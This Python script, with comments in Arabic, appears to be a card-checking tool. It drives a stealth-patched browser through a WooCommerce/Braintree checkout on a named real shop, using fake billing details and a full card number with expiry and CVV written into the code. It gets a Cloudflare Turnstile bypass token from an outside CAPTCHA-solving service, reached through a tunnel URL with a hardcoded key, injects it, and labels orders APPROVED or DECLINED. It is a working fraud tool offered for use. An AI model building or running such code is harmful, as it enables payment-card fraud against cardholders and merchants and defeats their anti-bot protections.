import asyncio
import json
import random
import re
import time
import uuid
from urllib.parse import urlparse, urlencode

import requests
from bs4 import BeautifulSoup

try:
    from faker import Faker
    _FAKER = Faker("en_US")
    HAS_FAKER = True
except ImportError:
    HAS_FAKER = False

# ═══════════════════════════════════════════════════════════════════
# CONFIG
# ═══════════════════════════════════════════════════════════════════
UMBRA_URL = "https://sources-blvd-reduced-renewal.trycloudflare.com"
UMBRA_KEY = "akana123"

FIRST_NAMES = ("gilda", "james", "mike", "sarah", "karen", "david", "lisa", "mark", "emma", "chris")
LAST_NAMES = ("brooks", "nguyen", "patel", "carter", "miller", "davis", "wilson", "anderson", "taylor", "thomas")
USER_AGENTS = (
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/137.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 Version/17.0 Safari/605.1.15",
)


def _local_prefix():
    return random.choice(FIRST_NAMES) + str(random.randint(10, 9999)) + random.choice(LAST_NAMES)


def generate_fast_email():
    prefix = _local_prefix()
    domain = random.choice(("gmail.com", "hotmail.com", "outlook.com", "yahoo.com"))
    return f"{prefix}@{domain}"


def _build_site_billing():
    return {
        "first_name": random.choice(FIRST_NAMES).capitalize(),
        "last_name": random.choice(LAST_NAMES).capitalize(),
        "address_1": "123 Main Street",
        "address_2": "Apt 4B",
        "city": "New York",
        "state": "NY",
        "postcode": "10001",
        "country": "US",
        "phone": "2125551234",
        "email": generate_fast_email(),
    }


# ═══════════════════════════════════════════════════════════════════
# UMBRA SOLVER
# ═══════════════════════════════════════════════════════════════════
class UmbraSolver:
    def __init__(self, api_url=UMBRA_URL, api_key=UMBRA_KEY, debug=True):
        self.api_url = api_url.rstrip("/")
        self.api_key = api_key
        self.debug = debug

    def log(self, msg):
        if self.debug:
            print(f"[UMBRA] {msg}", flush=True)

    def solve(self, site_url, timeout=180):
        try:
            params = urlencode({"url": site_url})
            full_url = f"{self.api_url}/v1/cloudflare/turnstile?{params}"
            self.log(f"Calling: {full_url}")

            resp = requests.get(
                full_url,
                headers={"X-API-Key": self.api_key},
                timeout=timeout,
                verify=False,
            )

            if resp.status_code != 200:
                self.log(f"HTTP {resp.status_code}: {resp.text[:200]}")
                return "", {}, ""

            data = resp.json()
            if data.get("ok") and data.get("result", {}).get("success"):
                token = data["result"].get("token", "")
                cookies = data["result"].get("cookies", {})
                ua = data["result"].get("user_agent", "")
                if token:
                    self.log(f"✅ Token: {token[:40]}...")
                    return token, cookies, ua

            self.log(f"Solve failed: {data.get('error', 'unknown')}")
            return "", {}, ""
        except Exception as e:
            self.log(f"Error: {e}")
            return "", {}, ""


# ═══════════════════════════════════════════════════════════════════
# PLAYWRIGHT CHECKOUT WIZARD
# ═══════════════════════════════════════════════════════════════════
class PlaywrightCheckout:
    def __init__(self, site_url, debug=True):
        self.base_url = site_url.rstrip("/")
        self.checkout_url = f"{self.base_url}/checkout/"
        self.cart_url = f"{self.base_url}/cart/"
        self.debug = debug
        self.umbra = UmbraSolver(debug=debug)

    def log(self, msg):
        if self.debug:
            print(f"[PLAYWRIGHT] {msg}", flush=True)

    async def _smart_fill(self, page, selectors, value):
        for sel in selectors:
            try:
                loc = page.locator(sel).first
                if await loc.count() > 0:
                    await loc.fill(value)
                    return True
            except Exception:
                continue
        return False

    async def _smart_click(self, page, selectors):
        for sel in selectors:
            try:
                loc = page.locator(sel).first
                if await loc.count() > 0 and await loc.is_visible():
                    await loc.click()
                    return True
            except Exception:
                continue
        return False

    async def run(self, card_str, product_id=None):
        try:
            from patchright.async_api import async_playwright
        except ImportError:
            return {"status": "ERROR", "message": "Patchright not installed"}

        parts = card_str.split("|")
        if len(parts) < 4:
            return {"status": "ERROR", "message": "Invalid card format"}

        card_num, card_mm, card_yy, card_cvc = parts[0], parts[1], parts[2], parts[3]
        if len(card_yy) == 2:
            card_yy = "20" + card_yy
        expiry = f"{card_mm}/{card_yy[2:]}"

        billing = _build_site_billing()

        async with async_playwright() as p:
            browser = await p.chromium.launch(
                headless=False,
                args=["--disable-blink-features=AutomationControlled"],
            )
            context = await browser.new_context(
                user_agent=random.choice(USER_AGENTS),
                viewport={"width": 1366, "height": 900},
                locale="en-US",
            )
            await context.add_init_script("""
                Object.defineProperty(navigator, 'webdriver', {get: () => undefined});
                window.chrome = {runtime: {}};
            """)
            page = await context.new_page()

            try:
                # 1. إضافة المنتج للسلة (لو product_id موجود)
                if product_id:
                    self.log(f"Adding product {product_id} to cart...")
                    await page.goto(f"{self.base_url}/?add-to-cart={product_id}", wait_until="domcontentloaded", timeout=30000)
                    await page.wait_for_timeout(2000)

                # 2. الذهاب للـ Checkout
                self.log("Opening checkout...")
                await page.goto(self.checkout_url, wait_until="domcontentloaded", timeout=60000)
                await page.wait_for_timeout(3000)

                # 3. ملء الـ Shipping
                self.log("Filling shipping...")
                await self._smart_fill(page, ['#shipping_first_name', '[name="shipping_first_name"]'], billing["first_name"])
                await self._smart_fill(page, ['#shipping_last_name', '[name="shipping_last_name"]'], billing["last_name"])
                await self._smart_fill(page, ['#shipping_address_1', '[name="shipping_address_1"]'], billing["address_1"])
                await self._smart_fill(page, ['#shipping_city', '[name="shipping_city"]'], billing["city"])
                await self._smart_fill(page, ['#shipping_postcode', '[name="shipping_postcode"]'], billing["postcode"])
                await self._smart_fill(page, ['#shipping_phone', '[name="shipping_phone"]'], billing["phone"])

                # الدولة والولاية
                try:
                    await page.select_option('#shipping_country, [name="shipping_country"]', 'US')
                    await page.select_option('#shipping_state, [name="shipping_state"]', 'NY')
                except Exception:
                    pass

                # 4. Continue to Shipping
                self.log("Clicking Continue to Shipping...")
                await self._smart_click(page, [
                    '#continue-to-shipping-btn',
                    'button:has-text("Continue to Shipping")',
                    'button[name="continue"]',
                ])
                await page.wait_for_timeout(3000)

                # 5. اختيار الـ Shipping Method
                self.log("Selecting shipping method...")
                try:
                    radio = page.locator('input[name="shipping_method[0]"]').first
                    if await radio.count() > 0:
                        await radio.check()
                except Exception:
                    pass

                # 6. Continue to Payment
                self.log("Clicking Continue to Payment...")
                await self._smart_click(page, [
                    '#continue-to-payment-btn',
                    'button:has-text("Continue to Payment")',
                ])
                await page.wait_for_timeout(3000)

                # 7. اختيار Braintree
                self.log("Selecting Braintree...")
                try:
                    await page.check('#payment_method_braintree_cc')
                except Exception:
                    pass
                await page.wait_for_timeout(2000)

                # 8. ملء الكارت في الـ iframes
                self.log("Filling card...")
                try:
                    number_frame = page.frame_locator('iframe[name="braintree-hosted-field-number"]')
                    await number_frame.locator('input[name="number"], input[type="tel"]').fill(card_num)
                    await page.wait_for_timeout(500)

                    exp_frame = page.frame_locator('iframe[name="braintree-hosted-field-expirationDate"]')
                    await exp_frame.locator('input[name="expiration"], input[name="expiration-date"]').fill(expiry)
                    await page.wait_for_timeout(500)

                    cvv_frame = page.frame_locator('iframe[name="braintree-hosted-field-cvv"]')
                    await cvv_frame.locator('input[name="cvv"], input[name="cvc"]').fill(card_cvc)
                    await page.wait_for_timeout(1000)
                except Exception as e:
                    self.log(f"Card fill error: {e}")

                # 9. حل Turnstile بـ UmbraSolver
                self.log("Solving Turnstile...")
                turnstile_token, cookies, ua = self.umbra.solve(self.checkout_url, timeout=180)

                if turnstile_token:
                    self.log("Injecting Turnstile token...")
                    # نحط الـ token في الصفحة
                    await page.evaluate(f"""
                        () => {{
                            const el = document.querySelector('input[name="cf-turnstile-response"]');
                            if (el) el.value = "{turnstile_token}";
                        }}
                    """)
                    # نضيف الـ cookies في الـ context
                    if cookies:
                        cookie_list = []
                        for k, v in cookies.items():
                            cookie_list.append({
                                "name": k, "value": v,
                                "domain": urlparse(self.base_url).netloc,
                                "path": "/",
                            })
                        try:
                            await context.add_cookies(cookie_list)
                        except Exception:
                            pass

                # 10. Continue to Order Review
                self.log("Clicking Continue to Order Review...")
                await self._smart_click(page, [
                    'button:has-text("Continue to Order Review")',
                    '#continue-to-order-review-btn',
                ])
                await page.wait_for_timeout(3000)

                # 11. Place Order
                self.log("Clicking Place Order...")
                await self._smart_click(page, [
                    '#place_order',
                    'button:has-text("Place Order")',
                    'button[type="submit"].alt',
                ])
                await page.wait_for_timeout(15000)

                # 12. قراءة الرد
                page_text = await page.inner_text('body')
                page_url = page.url

                if 'thank you' in page_text.lower() or 'order received' in page_text.lower() or 'order-received' in page_url:
                    return {"status": "APPROVED", "message": "Order placed successfully"}

                # دور على أي woocommerce-error
                try:
                    err = page.locator('.woocommerce-error').first
                    if await err.count() > 0:
                        msg = await err.inner_text()
                        return {"status": "DECLINED", "message": msg[:300]}
                except Exception:
                    pass

                return {"status": "DECLINED", "message": page_text[:300]}

            except Exception as e:
                self.log(f"Error: {e}")
                return {"status": "ERROR", "message": str(e)[:300]}
            finally:
                await browser.close()


# ═══════════════════════════════════════════════════════════════════
# MAIN
# ═══════════════════════════════════════════════════════════════════
async def main():
    SITE = "https://medicalmonks.com"
    CARD = "4269380085791246|05|2028|864"

    print("=" * 60)
    print(f"Testing Braintree Shop on: {SITE}")
    print(f"Card: {CARD}")
    print("=" * 60)

    checkout = PlaywrightCheckout(SITE, debug=True)
    result = await checkout.run(CARD)

    print("\n" + "=" * 60)
    print("RESULT:")
    print("=" * 60)
    print(json.dumps(result, indent=2, ensure_ascii=False))


if __name__ == "__main__":
    asyncio.run(main())
